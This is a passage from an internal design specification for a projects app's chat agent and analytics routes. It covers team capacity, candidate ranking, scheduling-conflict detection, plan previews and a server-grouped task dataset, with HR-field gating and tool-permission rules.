   chat until WS-40. There is no interim gate on `projects:settings:write`.
   The chat may archive where the manifest already lets it, and a person
   deletes in the app.
2. **Grants.** `POST /projects/nodes/{id}/grants` writes visibility. CLAUDE.md
   §3a rule 3 stops an agent from writing a live organization's membership.
   A grant is narrower than membership, and this spec puts it in class X
   until the owner says otherwise.

   **Answer (owner, 2026-09-29).** The chat does not write grants. `POST
   /projects/nodes/{id}/grants` stays class X, and so does the grant
   `DELETE`. The chat may propose a grant in words, and a person applies it
   in the app. §9 records this as D-PM-40.
3. **The tier.** `tier-balanced` by default, or `tier-powerful` as the Tasks
   rail chose. The cost difference is real once H-42 prices the card.

   **Answer (owner, 2026-09-29).** `tier-balanced` stays the default. Review
   it after H-42 prices the rate card.

---

## 13. Team intelligence — plan, assign, capacity, conflicts (S7)

**Owner directive, 2026-09-23.** The chat must plan projects and work out who
should take a task. It must know what each person on the team can do. It must
find where work overlaps and interferes.

Every reusable insight must also appear in the
Analytics and Reports apps. The server computes what is common. The agent
computes only what is uncommon, on the fly.

### 13.1 The answer

**Most of the arithmetic exists, and the chat reaches almost none of it.**
The People app owns it. The chat's manifest allows only `/projects/*`. One
route already crosses: `people_for` reads `GET /projects/assignees`, which
gives an HR-tier caller contracted hours, load, top skills and end-date
warnings (`assignees.py:22-26`). But it matches people by name, it ranks
nobody, it has no window, and it sees no conflicts. S7 follows its precedent:
the HR gate, and a function-local import of the People helpers.

| Question | The seam that already answers it | Where it lives today |
|---|---|---|
| How many hours does a person have? | `person_schedule`, `contracted_hours_per_week`, `working_hours_between` (absences subtracted) | `gateway/work_schedule.py` |
| Does their dated work fit before each due date? | `at_risk_tasks` (cumulative), `classify` (the five pills) | `gateway/workload.py` |
| Who fits this task? | `score_skills` (level × recency), `rank_candidates` (skill × spare hours × away) | `routes/people/search.py`, `routes/people/suggestions.py` |
| Who should help whom? | The rebalancing suggester | `routes/people/suggestions.py` |
| Does a task start before its blocker ends? | `conflicts()` | `src/app/projects/lib/timeline.ts:670`, the browser only |

**S7 exposes these seams under `/projects/*` and adds no second arithmetic.**
Each new route calls the functions above. The Analytics panel, the report
section and the chat tool all read the same route, so the three cannot
disagree.

### 13.2 Rules that bind every S7 route

1. **One arithmetic.** Hours come from `work_schedule.py`. Fit comes from
   `score_skills` and `rank_candidates`. Pills come from `workload.classify`.
   A route that computes any of these again is a defect.
2. **The viewer's scope.** Task counts use `task_visibility_clause` and
   `reportable_with_ancestors_clause`, as `analytics.py` does. A rollup is not
   a licence to see work the viewer cannot open.
3. **The HR tier is gated.** Skills, contracted hours, spare hours, absences,
   end dates and `max_concurrent_tasks` need `admin:members:read`
   (`can_read_hr_fields`, `people_center_app.md` §4.2). Without it, a route
   returns the task half only and says `hr_visible: false`. Then the chat
   says that an admin can see capacity. It does not guess.
4. **No estimate, no hours.** If no open task carries an estimate, the
   route omits the hours-based figures and says so. `classify` already does
   this. A zero is never shown as "free".
5. **The window is explicit.** Each route takes `horizon_days` (default 14,
   the People dashboard's `HORIZON_DAYS`) and prints the dates it covered.

### 13.3 S7a — Capacity

`GET /projects/analytics/capacity?project_id=&include_subtree=&horizon_days=`

The route returns one row for each person who holds open work in scope, and
one row for unassigned work. A row carries these figures:
- Open tasks, overdue tasks, and estimated hours left.
- Contracted hours in a week, and working hours in the window with absences
  subtracted.
- Committed hours in the window, and spare hours.
- Absences in the window, and an end date before the window closes.
- The at-risk tasks, with the shortfall on each.
- The pill and its reason, from `classify`.
- Tasks in progress against `max_concurrent_tasks`.

**Four rules for the build.**
1. **Counts use the Load predicate.** The route builds its task counts from
   `analytics.py`'s `scope_clause` and the `open_where` of `load`. It does not
   use the People dashboard's `_OPEN` and `project_clause`. Otherwise the
   Capacity panel and the Load panel beside it disagree about open work.
2. **The row arithmetic moves to a leaf module.** `dashboard.py::_row` fixes
   its window and reports spare hours when nothing is estimated. Its
   arithmetic moves to `gateway/capacity.py`, outside both route packages,
   with a `horizon_days` input. The People dashboard and this route both call
   it. A `/projects` route imports People helpers inside the function, as
   `assignees.py` does, to avoid the import cycle.
3. **Two windows, named.** The pill is the People dashboard's pill:
   `classify` compares this Monday-to-Sunday week with contracted hours.
   Spare hours and at-risk tasks use the `horizon_days` window. The response
   carries both windows.
4. **`capacity` is an opt-in report section.** It goes into `SECTIONS` and
   not into `_DEFAULTS`. Otherwise every saved report with no `sections` key
   starts to show capacity.

**Surfaces.** The Analytics app gets a Capacity panel beside Load. Reports get
the section kind `capacity`, in `reports.py` `SECTIONS`, `RenderedBody`,
`reportEmail.ts` and the chat's `_REPORT_SECTIONS`. The chat gets
`team_capacity`, class A. Since R5f of `projects_reports.md` (2026-09-29), the
Overview of the Reports app shows the Capacity panel, and the Analytics app is
gone.

**As built, 2026-09-23.** Six facts that the rules above do not say.
- **Two scopes on one row.** The row's task half is this scope, and it is
  Load's count. The hours read every open task the caller can see, in any
  project, so a person busy elsewhere shows no spare hours here. Owner
  direction. `all_work` carries the counts that the hours measure.
- **The People dashboard keeps its output.** It calls `person_capacity`, and
  it still reports spare hours when no task has an estimate, with
  `hours_basis` beside them. Only the capacity route drops those keys (§13.2 rule 4).
- **The HR half also carries the top skills** from `people_skills`, strongest
  level first. Owner direction.
- **`skill_projects/writes.py` `REPORT_SECTIONS` is a fifth list.** The chat
  saves a report through it, so the lockstep test holds it too.
- **Load leads the Analytics panel grid**, so Capacity sits beside it. The
  node dashboards already lead with Load. The route lives in
  `routes/projects/analytics_capacity.py`, and Load's predicate is the named
  `analytics.load_open_where`, which both routes call. Since R5f, the
  Overview of Reports draws the panels in the order of `RenderedBody`, and
  Load comes after Forecast and Overdue.
- **One dated bound for two callers.** `gateway/capacity.py` `dated_until`
  reaches this Sunday for the pill and includes the horizon's last day. The
  People dashboard and the capacity route both read it. Review round 1 found
  a one-day horizon that hid Friday's work from the pill.

### 13.4 S7b — Fit and rebalancing

`GET /projects/tasks/{id}/candidates` ranks people for one task by
`rank_candidates`. The draft form is
`GET /projects/candidates?title=&tags=&due=`.
It ranks people for a task that does not exist yet, which planning needs. Each
candidate carries the skills that matched and the spare hours before the due
date. It also carries the warnings: away on the due date, leaving before it,
or over `max_concurrent_tasks`.

`GET /projects/analytics/rebalance` is the People suggester scoped to a
project subtree. It lists the at-risk tasks with the helpers who fit them, and
the idle people with the unassigned work that fits them.

**Surfaces.** The assignee picker in the task panel shows "Suggested" above the
name search. The chat gets `fit_for_task` and `rebalance`, both class A.
Assigning stays the class B `assign` with its card.

**Rules for the build.** The S7b audit (2026-09-23) found six decisions that
the text above does not make. These are the decisions.

1. **No HR grant, no candidates.** A caller without `admin:members:read` gets
   200, `hr_visible: false`, and no `candidates` key. A ranked list of names
   still says who holds which skill, so names alone are an oracle
   (`people_center_app.md` §4.2). The picker then hides "Suggested". The
   rebalance route leaves out `at_risk` and `pickups` in the same way.
2. **No estimate, rank by skill and availability — for the whole list.** If
   `hours_basis` is false for ANY candidate, the route calls
   `rank_candidates` with a neutral spare figure of 1 for EVERY candidate. So
   every rank is skill × away, and the ranks stay comparable. A mixed list
   would put a person with no basis 30 times below a person with 30 spare
   hours, from a figure the reader cannot see. The response then leaves out
   `spare_hours` for every candidate and carries one `hours_note`. `rank_candidates` itself does not change, and
   `test_people_suggestions.py` passes unchanged.
3. **The match text.** It is the title, the tag names, and the first 500
   characters of the description. A tag often names the skill that the title
   does not. A long description mentions skills in passing, so it is capped.
4. **The pool and the window.** The pool is every active person in `people`
   with an email. The task's assignees and agents are left out. Spare hours
   come from `person_capacity` over all the work the caller can see. The
   horizon is the days from today to the due date, clamped to 1 to 90, or 14
   days if the task has no due date. The response prints the window.
5. **Warnings wrap the candidate.** The route wraps each `Candidate` with a
   `warnings` list: away on the due date, an end date before the due date,
   and more tasks in progress than `max_concurrent_tasks`. The `Candidate`
   model in `suggestions.py` does not change.
6. **One join for the suggester.** The join of at-risk tasks to helpers, and
   of idle people to unassigned work, moves into a leaf function in
   `gateway/capacity.py`. `/people/dashboard/suggestions` and
   `/projects/analytics/rebalance` both call it. The rebalance route filters
   the at-risk tasks to its scope, and takes the unassigned tasks from the
   Load `scope_clause`. The helpers and the idle people come from the rule 4
   pool. A person is idle when `person_capacity` gives the pill `idle`, over
   all the work the caller can see.

**Names.** The chat tool is `fit_for_task`, because `suggest_assignees` is
already the name of the picker's route function in `assignees.py`. "Suggested"
renders in `TaskBody` only, never in `BulkBar` or `MoveTasksDialog`, because
it needs one task.

**As built, 2026-09-24.** Seven facts that the rules above do not say.
- **Where each part lives.** The two candidates routes are in
  `routes/projects/candidates.py`, and the rebalance route is in
  `routes/projects/analytics_rebalance.py`. `pool_capacity` reads the rule 4
  pool with the S7a capacity SQL. `rank_for_text` applies rule 2 over
  `rank_candidates`, and both routes rank through it.
- **Who "any candidate" is (rule 2).** It is a pool person whose skills match
  the text. `rank_for_text` finds them with `rank_candidates` itself, one
  person at a time with the neutral figure. So neither new route module
  scores a skill. The pickup match inside `rebalance_join` still calls
  `score_skills`, because it is the People suggester's own loop, moved.
- **The pool excludes alumni and keeps active people.** A contractor or an
  invited person is not in the pool. The rebalance route still reads the
  at-risk work of every directory person who is not alumni.
- **Availability.** For one task, `away` is an absence on the due date. For
  an overdue task, or a task with no due date, it is an absence today. For the rebalance route it is today, as on
  the People dashboard. The picker prints one absence once.
- **The rebalance route follows rules 2 and 3 too.** Each at-risk task ranks
  its helpers through `rank_for_text` over the rule 3 match text. A task whose
  helpers lack an hours basis shows no `spare_hours` and one `hours_note`.
- **The People suggester keeps its output, except for a shared task.** It
  calls `rebalance_join` with plain `rank_candidates` over the title. A
  comparison of 400 random boards gave the same JSON before and after the
  move, and `test_projects_analytics_rebalance.py` pins one board by hand.
  One change is on purpose (review round 1). The join lists a task with two
  holders ONCE, and no holder helps on it, as rule 4 says. Before, the task
  appeared once for each holder, and each holder helped the other.
- **The first two warnings need a due date.** With no due date there is no day
  to be away on or to leave before. The concurrency warning needs none.

### 13.5 S7c — Conflicts

`GET /projects/analytics/conflicts?project_id=&include_subtree=&horizon_days=`
returns one list.
Each row carries its kind, the tasks and people it names, and one sentence
that says why.

| Kind | Rule | HR tier |
|---|---|---|
| `dependency_order` | A task starts or is due before a task that blocks it is due | no |
| `blocker_late` | A blocker is overdue, and the work it blocks is still open | no |
| `parallel_person` | On one day, one person holds 3 or more open tasks whose start-to-due spans all cover that day, in 2 or more top-level projects | no |
| `overcommitted` | A person's dated work does not fit before a due date (`at_risk_tasks`) | yes |
| `absent_on_due` | A task is due on a day its assignee is away (`absent_on`) | yes |
| `over_concurrency` | A person has more tasks in progress than `max_concurrent_tasks` | yes |
| `leaving` | An assignee's end date is before the task's due date | yes |

**The dependency rule moves to the server.** Today it exists only in
`timeline.ts`. The route owns it, and the timeline keeps its copy for live
feedback while the member drags. One fixture file of cases runs against both,
so the two cannot drift.

**Surfaces.** A Conflicts panel in the Analytics app. The report section kind
`conflicts`. The chat tool `find_conflicts`, class A. Since R5f of
`projects_reports.md` (2026-09-29), the Overview of the Reports app shows the
Conflicts panel.

**Rules for the build.** The S7c audit (2026-09-24) found twelve decisions
that the text above does not make. The owner took four decisions on
2026-09-24: one in rule 4, one in rule 5 and two in rule 6. The rest follow
the S7a and S7b precedent.

1. **The query.** The route takes `project_id`, `include_subtree` and
   `horizon_days`. It uses `check_horizon` (1 to 90, default 14) and
   `scope_clause`, as S7a does.
2. **One pure predicate, one fixture.** `gateway/conflicts.py` holds a pure
   `dependency_conflict(blocker, blocked)`. It is the rule of
   `timeline.ts:670`: a conflict is `interval(blocker).to` strictly after
   `interval(blocked).from`, so a shared day is the normal handover. A task
   with one date uses it for both ends, a due date before the start date is
   swapped, and a completed blocker never conflicts. Only `blocks` links
   count, from `source_task_id` to `target_task_id`.
   `tests/fixtures/projects_dependency_conflicts.json` pins these cases, and
   both the pytest and `timeline.test.ts` read it. Every `due_at` in the
   fixture is noon UTC, so no case depends on the machine's time zone. The
   timeline's own behaviour does not change.
3. **The server's day.** The day of `due_at` is its UTC date, as `_due` and
   `workload.as_date` read it. "Today" is `date.today()`, as S7a and S7b use.
   The UI writes due days at noon local time, so the browser and the server
   agree within 11 hours. S7c makes no other change to this.
4. **Dependency scope and visibility.** The blocked task is open and in scope
   (`load_open_where`). The blocker passes `task_visibility_clause` and is not
   archived, in any project. A blocker the viewer cannot see gives no row, and
   no count says that a row was dropped. **A blocker in a stopped project
   still counts** (owner, 2026-09-24): the blocked task still waits on work
   that nobody is doing.
5. **A late blocker gives one row.** `blocker_late` means the blocker is open
   and its `due_at` is before `now()`, the predicate of Load's overdue. **If a
   pair is both late and misordered, it gives only `blocker_late`** (owner,
   2026-09-24). That is the fact to act on, and it implies the order problem.
6. **`parallel_person` needs three.** Only open, visible tasks with both a
   start date and a due date count. A span covers the days from its start to
   its due day, and both days count. **The row fires when, on one day, a person holds 3 or more such
   tasks, in 2 or more top-level projects** (owner, 2026-09-24). A sub-project
   counts as its root project, so the key is `root_project_id`. The route
   counts a person's tasks over ALL the work the caller can see, as rule 8
   does, because a project's own scope has only one root and the kind could
   never fire there. The row fires only when at least one task on that day is
   in scope, and it lists the in-scope tasks first. Agents are left out. A
   person gives at most one row. It names the busiest day, the tasks on that
   day up to 5, and `tasks_total`.
7. **The HR kinds reuse S7b.** `candidate_warnings` splits into predicates
   that return a kind, and its string output stays byte-identical, so
   `test_projects_candidates.py` passes unchanged. `absent_on_due` uses
   `absent_on` on `availability_day`, so a partial absence counts and an
   overdue task checks today. `leaving` means `end_date` before the due day.
   `over_concurrency` uses the S7a `in_progress` count over all visible work.
8. **`overcommitted`.** The route calls `person_capacity` over all the work
   the caller can see, as S7a does. It gives one row for each at-risk task in
   scope, with its shortfall. The sentence says that the hours include work in
   other projects.
9. **The HR gate.** Without `admin:members:read`, the four HR kinds are absent
   and the response says `hr_visible: false`, as S7a and S7b do.
10. **The window.** `horizon_days` bounds the kinds that depend on a date:
    `absent_on_due`, `leaving`, `overcommitted`, and `parallel_person` days in
    the window. An overdue task is always in the window, because rule 7 checks
    it today, and that is the row that matters most. `dependency_order` and `blocker_late` ignore it, because a
    wrong order is wrong whenever it falls.
11. **Shape and cap.** Each row carries `kind`, `task_ids`, `people`,
    `sentence` and `severity`. `severity` is `high` when a due date is at
    stake (`blocker_late`, `overcommitted`, `absent_on_due`, `leaving`), and
    `medium` for the rest (`dependency_order`, `over_concurrency`,
    `parallel_person`). No other value exists. The response keeps at most 200 rows, carries
    `total` and `by_kind`, and sorts by kind, then by due day, with a stable
    sort. The report section caps like `load`.
12. **Report and chat.** `conflicts` goes into `SECTIONS`, not into
    `DEFAULT_SECTIONS`. `find_conflicts` is class A and GET only. The manifest
    row is `Route("GET", "/projects/analytics/conflicts", "find_conflicts", "A")`.

**Two known weak spots the server must not copy.** `TimelineView.tsx:1496`
checks only the first blocker of a row, and `conflicts()` reads the browser's
local day. The route checks every visible blocker, and reads the UTC day.

**As built, 2026-09-24.** Eight facts that the rules above do not say.
- **Where each part lives.** The route is
  `routes/projects/analytics_conflicts.py`. The pure rules are in the leaf
  module `gateway/conflicts.py`: the dependency rule, the parallel day, the
  severity, the sort and the cap. The S7b warnings split into
  `away_warning`, `leaving_warning` and `concurrency_warning`, and
  `warning_kinds` returns each one with its kind.
- **A parallel span includes its due day** (owner, review round 1). Work
  that is due today is the parallel work that matters most. The first build
  stopped each span one day early, and then three tasks due today gave no
  row. The dependency rule keeps its handover day, because that rule is about
  order and this one is about load. The rule is in one function,
  `parallel_days`.
- **The row carries more than rule 11 names.** `due_on` is the day that the
  sort reads. For `dependency_order` it is the first day of the blocked task.
  For `blocker_late` it is the due day of the blocker. `parallel_person` adds
  `day` and `tasks_total`, and `overcommitted` adds the three hours figures.
  `people` holds an address and a directory name for each person.
- **The response names its own vocabulary.** `kinds` lists the kinds that
  this caller may see, and `by_kind` has one key for each of them. Without
  the HR grant, no HR kind name is in the body at all.
  `window.ignored_by` names the two dependency kinds.
- **The dependency kinds hide what no board shows** (review round 1). A
  blocker in triage gives no row, because a parked task is on no board. A
  row names no agent address. When a blocker's due date is before its start,
  the sentence names its start date as the end, and says so.
- **The HR kinds read the holders that the directory knows.** A holder with
  no `people` row has no schedule, absences or end date, so that holder
  gives no HR row. `over_concurrency` names the tasks in progress in scope.
- **The report section caps at 20 rows**, the cap of `load`, and it carries
  `total` and `by_kind`. The chat fences each sentence, because a sentence
  carries task titles.
- **The panel draws 12 rows**, then says how many the server sent. Severity
  uses the status vocabulary: `high` is the destructive token and `medium`
  is the warning token. The dot carries the severity, and the label stays in
  the foreground colour. The visual review found warning text too faint on a
  light card.

### 13.6 S7d — Plan with capacity

`propose_plan` gains two inputs and one check:
- A start date on each task, optional.
- Dependencies, written as `blocks` links after the tasks exist, under the
  same one card.
- For each named owner, the fit from §13.4 and the hours from §13.3, printed
  on the plan card row. The card marks a row whose owner lacks the skills or
  the hours.

The plan still creates everything under one card, in one batch.

⚠️ **Amended 2026-10-17 (§26).** A row can have no owner. That row shows no
fit, no hours and no mark, and the plan creates it with nobody assigned.

**No phases (owner, 2026-09-24).** The first draft of this section created
phases as parent tasks. The owner declined them. The Projects app already has
stages, which are the workflow steps a task moves through (Backlog, To do, In
progress, Done). For a team of this size, start dates and dependencies carry
the order of a plan, and the Timeline draws it. A plan big enough to need
grouping uses sub-projects, which exist already. A phase would also add a
parent task that needs an owner and that the analytics would count as work.

⚠️ **Amended 2026-10-18 (§27).** A row can carry a `phase` label. The card
groups and folds the rows under it. The label makes no task, and nothing
stores it.

**Rules for the build.** The S7d audit (2026-09-24) found these decisions. The
owner took rules 1, 2 and 3 on 2026-09-24.

1. **Fit for the named owner** (owner). Each row shows the fit of the owner
   the plan names: the matched skills, the spare hours and the warnings. If
   the owner matches no skill, the row says so. It does not fall back to the
   top 3 of §13.4.
2. **Hours across the plan** (owner). For each owner, the route adds the
   owner's plan rows to their existing visible work, in due-date order, and
   walks them with `at_risk_tasks`. So five rows that each fit alone, and
   together do not, mark the rows where the hours run out.
3. **A mark warns and never blocks** (owner), as D-PM-12's arrow does. The
   member can still create the plan. The confirm card repeats every mark,
   after the server computes the marks again for the owners the member
   edited.
4. **No HR grant, no fit.** A planner without `admin:members:read` sees no
   fit, no hours and no mark. The card says in one line that an admin can see
   capacity (§13.2 rule 3).
5. **One read: `POST /projects/plan/preview`.** It takes the rows and returns,
   for each row, the fit and the hours across the plan, and the dependency
   warnings from `gateway/conflicts.dependency_conflict`. It writes nothing,
   so it goes into `READ_ONLY_POSTS`. One call serves the whole plan, which
   avoids one full-pool read per row, and the skill never carries its own copy
   of the dependency rule.
6. **Stable row keys.** Each row carries a `key`, and `after` lists the keys
   of the rows that block it. If the member drops a row, its links drop too,
   and the confirm card lists the dropped links.
7. **Refuse before the card, with zero writes,** for a start date after the
   due date, an unknown key in `after`, a row that blocks itself, or a
   `blocks` cycle (a pure topological check). The server's
   `assert_no_block_cycle` stays as the fence behind it.
8. **The write order.** The project node, then the tasks with `start_date`,
   then the assignees, then the links. `MAX_BATCH` (50) counts the tasks. If
   the confirm card body would pass the card's 4000-character limit, the tool
   refuses, because a cut card is not consent.
9. **A partial failure stops and says what exists.** At the first refusal the
   tool stops. The receipt lists every task it created with its `full_id`,
   names the row that failed, and counts the rows it did not try. It archives
   nothing by itself, because that would be a class C act with no card.
10. **The same checks as `create_task`.** Owners pass `_unknown_addresses`
    (H-162). Impact, urgency and effort go back and forth through the submit,
    so the sort score after the submit is the score the card showed.
11. **Lockstep.** The planCard catalog line changes together with the
    component (`genUITemplates.test.ts`). The receipt in `ProjectToolCards.tsx`
    and step 3 of W1 in `instructions.md` change in the same slice.

**As built, 2026-09-24.** Fourteen facts that the rules above do not say. The
dispatch named five gaps, and three of them change what a member sees.
- **Where each part lives.** The read is
  `routes/projects/plan_preview.py`. The tool is `forms.py` `propose_plan`.
  The card's decisions are in `lib/planCard.ts`, and `PlanCard` in
  `genUITemplates.tsx` draws them.
- **A full owner keeps the skill match** (gap 1, member-visible).
  `rank_candidates` drops a person with no spare hours. So the preview
  ranks the named owner with the neutral spare figure 1, as `rank_for_text`
  does. The row shows the skills, and the hours tell the member separately
  that the owner is full.
- **No estimate on the owner's other work** (gap 2, member-visible). The
  plan rows carry an effort, so the walk always has a basis. When none of
  the owner's other open work carries an estimate, the row keeps its hours
  and carries one note. That row shows no spare hours, because a spare
  figure there reads as free time.
- **The request** (gap 3). The body is
  `{rows: [{key, title, owner, effort_mins, start?, due, after?}]}`. The
  route refuses these with 422 before a session opens: more than 50 rows, a
  bad or repeated key, a start after the due date, and an `after` key that
  names no row. A body key
  that the model does not declare gets 422, so a body cannot name a member
  or a tenant (R5).
- **The window** runs from today to the plan's last due date, clamped to 1
  to 90 days, and the body prints it. A row due after the window, or before
  today, says that the walk did not check it.
- **Two reads.** The tool reads the preview before the plan card, and again
  after the submit. The second read covers the whole submitted plan, not
  only the owners the member edited. A dropped row changes the hours of the
  rows beside it.
- **Owners resolve twice.** Before the plan card, a name that does not
  resolve is not a refusal. The row says "owner not resolved", and the
  member can correct it. After the submit, the strict resolution of
  `create_task` applies.
- **A refused preview is not a refusal.** The plan card then says that
  the tool could not check capacity, and the member can still create the plan.
  A lost connection on the preview does the same (review round 1).
- **An owner that did not resolve is marked for every planner** (review
  round 1). A name is picker data that every member reads, so the mark
  "owner not resolved" does not need the HR grant or a preview.
- **A lost connection mid-batch gives the partial receipt too** (review
  round 1). The `stopped:` line then says that the write may or may not
  have landed, and asks the member to read the project before a retry.
- **The effort of a row is 0 to 129600 minutes**, the bound of the preview
  route. The tool refuses a row outside it before the card (review round 1).
- **The partial receipt.** A `stopped:` line makes the receipt card read
  "stopped part way", in the warning tone. It still opens the first task.
- **The card lays out a block for each task**, not a table (visual review).
  The rail beside the board is narrow, and a five-column table cut the title
  and the owner to a few letters. The card prints each warning about order
  in plain words. The confirm card keeps the fence.

### 13.7 S7e — On-the-fly analysis

`task_dataset(project_id, filters, columns)` returns a compact table of up to
500 tasks in the viewer's scope. The columns are in rule 4. The agent uses it
for an uncommon question, for example cycle time by tag or the share of work
each stage holds. For a figure over the whole set, the server groups the rows
and computes the figure (rule 7). The chat explains the figure. It does not add
rows up itself.

**The rule for a number the chat computes.** The answer says that the chat
computed it, and from how many rows. If the table was truncated, the chat does
not compute a total from it. A figure that people ask for twice is a
candidate for a server read and a report section, and the chat says so.

**The owner's answers, 2026-09-24.** The S7e audit returned NO-GO, because
three product decisions were open. The owner answered all three on
2026-09-24.

- **O1 · No code execution over member data.** The chat writes no dataset file
  and runs no script. The server computes. The instructions forbid
  `write_artifact`, `run_script` and `code_task` over the dataset rows. **This
  fence is ADVISORY** (R7). Those three are floor tools, and a tool scope
  cannot remove them. No test can stop the model from calling them.
  **⚠️ D85 reverses O1 (owner, 2026-10-03).** Code that the Projects agent
  writes may work on the project and task data that the asking member can
  already see. That code runs only in the sandbox container of the
  organization, with no network (`maf_coding_engine.md` §7.9). The HR-only
  fields stay gated, as O3 says. Until the sandbox covers projects-assistant,
  the agent holds no `run_script` and no `code_task`. So WS43-F23 now
  ENFORCES that half of the fence. The `write_artifact` half stays ADVISORY.
  **WS-43u (D86) changed the instructions on 2026-10-04.** A run that holds
  `run_command` reads the section "Code in the sandbox"
  (`acb_skills/addendum.py`, `maf_coding_engine.md` §16.3). The section
  comes before the ban. A run without `run_command` keeps the ban, which
  now names no withheld tool. The owner kept delegation in such a run on
  2026-10-03, so the sandbox has no network, but an agent that the run calls
  runs outside it. Since H-236 (2026-10-04), that agent gets no egress tool.
- **O2 · The server groups the data.** The route takes an optional `group_by`
  from an allowlist and a `measure` from an allowlist. The server returns
  exact figures. The model picks figures and explains them. It never adds
  rows up itself.
- **O3 · Per-person counts for every member, per-person speed for admins
  only.** A member may group by assignee to count tasks. `estimate_sum` and
  the two cycle measures, grouped by assignee, need `can_read_hr_fields`
  (`admin:members:read`). Without the grant, those keys are ABSENT, not null,
  and the response says `hr_visible: false`. This is §13.2 rule 3.
  Amended 2026-09-28 (`projects_reports.md` §9, Q10). A member counts tasks
  by assignee only for the people that §7.1 allows.
- **O4 · Token cost** is advisory. A full table of 500 rows costs many tokens.
  The tool asks for a short default column set, and a grouped read costs one
  line for each group. H-42 prices the tiers. No slice measures this cost.

**Rules for the build.** The spec-auditor wrote these on 2026-09-24, after the
owner's answers. They follow the S7c and S7d precedent.

1. **One read and no file.** The route is
   `GET /projects/analytics/dataset?project_id=&include_subtree=&state=&columns=&limit=&group_by=&measure=&<filters>`,
   in `routes/projects/analytics_dataset.py`. It is the class A tool
   `task_dataset` in `reads.py`, with the manifest row
   `Route("GET", "/projects/analytics/dataset", "task_dataset", "A")`. The
   tool writes nothing. The instructions forbid `write_artifact`,
   `run_script` and `code_task` over its rows (ADVISORY, O1). Since D85 the
   injection seam enforces the `run_script` and `code_task` half (O1).
2. **The scope is Load's or Throughput's, never a third.** `state=open` is
   exactly `load_open_where` plus `load_params`. That carries the D-PM-32(b)
   stopped-project exclusion. `closed` and `all` use Throughput's scope
   (`scope_clause`, `task_visibility_clause` and the triage exclusion), with
   `archived_at IS NULL`. A missing `project_id` means the portfolio. An
   unreadable project gives 404. An R8 test checks that the open count
   equals the `analytics/load` total for the same scope.
3. **One cycle time.** `cycle_hours` and the completion come from
   `cycle_cte_sql`: the first `in_progress` to `done` on the activity spine.
   `completed_at` on the task row clears when a task opens again, so the route
   never reads it. A source test asserts the import, and that the module has
   no `completed_at` subtraction. A median and a p90 never become a mean.
4. **Columns come from an allowlist of 17.** The first nine are `number`,
   `full_id`, `title`, `project`, `root_project`, `status`,
   `status_category`, `type` and `tags`. The other eight are `assignees`,
   `estimate_mins`, `start`, `due`, `completed_at`, `created_at`,
   `cycle_hours` and `blockers`. `columns=` picks a subset. An
   unknown name gives 422. The table includes the tag names and the status
   names, because the examples above need them.
5. **Blockers follow §13.5 rule 4.** Only `blocks` links count. The blocker
   must pass visibility and must not be archived. A blocker that the viewer
   cannot see gives nothing. An R8 test proves that the id and the title of a
   hidden blocker are absent.
6. **The cap is visible.** The default limit is 200 and the maximum is 500. A
   limit above 500 gives 422. The sort is stable on `created_at`, then `id`.
   `total` and `truncated` are always present. There is no second page.
7. **Group on the server when the chat asks (O2 and O3).** `group_by` is one
   of `tag`, `status`, `status_category`, `project`, `assignee`, `type`,
   `created_week` and `completed_week`. `measure` is one of `count`,
   `estimate_sum`, `cycle_hours_median` and `cycle_hours_p90`. An unknown
   value gives 422. With `group_by` set, the response returns groups
   (`key`, `label`, `value`, `n`) and no rows. The server computes the median
   and the p90 over the full filtered set, not over the capped rows. Take
   `assignee` with `estimate_sum` or a cycle measure, and a caller without
   the HR grant. Then the value keys are absent and `hr_visible` is false. A
   test proves that they are absent. The server marks an agent in an assignee
   group. **The rows follow O3 too** (fix rounds 1 and 2, 2026-09-24). A
   row for a caller without the HR grant NEVER carries `cycle_hours` or
   `estimate_mins`, whatever else the request names. The server drops them
   and lists them in `hidden_columns`, and the body says `hr_visible: false`.
   A narrower rule, which dropped them only beside `assignees`, failed to one
   join. A call for `full_id,cycle_hours` and a call for `full_id,assignees`,
   joined on the task, give each person's speed. `assignees` stays, and so
   does `group_by=assignee&measure=count`, because a count per person is
   for every member. A grouped measure behind an assignee filter hides its
   value in the same way.
   **A group of fewer than K = 3 people hides its value** (fix round 2). The
   server counts the distinct people in each group, and an agent is not a
   person. It counts only the people whose tasks FEED the measure (round 3).
   A task with no cycle time adds nothing to a median, and a task with no
   estimate adds nothing to a sum, so its owner does not count toward K.
   The server trims and lower-cases each address first. Without the grant, a group with fewer than 3 people carries no
   `value` and no `measured`, it says `measure_hidden: true`, and it keeps
   `n`. A tag that only Ana uses, or a project where only Ana works, is
   Ana's speed under another name. With 3 people, no one member of the
   group reads another's figure by taking their own out. Cycle time by tag
   or by stage stays available as a server group under this rule.
8. **The label rule.** Every figure that the chat derives carries "computed by
   the assistant from N of M tasks, not an Analytics figure". A
   `statDashboard` tile title begins "Computed from N tasks". With
   `truncated=yes`, the chat computes no total, share or median over the
   whole set, and the tool trailer says so. A grouped figure from the server
   is labelled "from the server, N tasks". It is exact, so the chat may
   summarise it.
9. **The instructions change in the same slice.** Three places forbid or
   contradict a computed number: the analytics line, the chart line and the
   numbers rule. The slice writes them again around rules 1, 7 and 8. Tests
   pin the new
   sentences, in the `_w1` and `_files_section` style. The S9 «» rules stay.
10. **The tool output shape.** A header line, then one line for each row,
    with the cells separated by pipes. Titles and names pass through
    `client.data()` and are cut to 80 characters. The trailer is
    `rows=N total=M truncated=yes|no scope=…`. Grouped output is one line for
    each group, `key · value · n`, and a trailer.
11. **Lockstep.** `skill_projects.__all__`, `config.json` `own_tool_scope`,
    the `agents.py` description and MANIFEST change together.
    `test_projects_chat_coverage.py` and `test_projects_agent.py` pass.
12. **R4.** The status header, the §10 row, the board row (`work_plan.md`
    WS-27) and the INDEX line say that S7e is built.

**The filters.** The route takes the `build_task_filters` names, and three
more: `created_after`, `completed_after` and `completed_before`. Any other key
gives 422. S7e has no HR column on a row. Hours, skills and absences stay in
`team_capacity` and `fit_for_task`.

**As built, 2026-09-24.** Nine facts that the rules above do not say.
- **Where each part lives.** The route is
  `routes/projects/analytics_dataset.py`, and the tool is `reads.py`
  `task_dataset`. Throughput's scope now has a name,
  `analytics.history_where`, and Throughput calls it. That is the S7a
  precedent for `load_open_where`, and it keeps the scope in one place.
- **The completion window is 26 weeks**, the widest Throughput window. The
  route calls `cycle_cte_sql` with that window. A completion that is older
  has no `completed_at` and no `cycle_hours`, and the response prints
  `cycle_window`. `completed_at` is the first `done` on the spine. A
  cancellation is not a completion, so a cancelled task has neither value.
- **The completion filters read the spine too.** `completed_after` and
  `completed_before` compare the same `done` that `completed_at` prints.
- **A blocker is open and not in triage**, as in
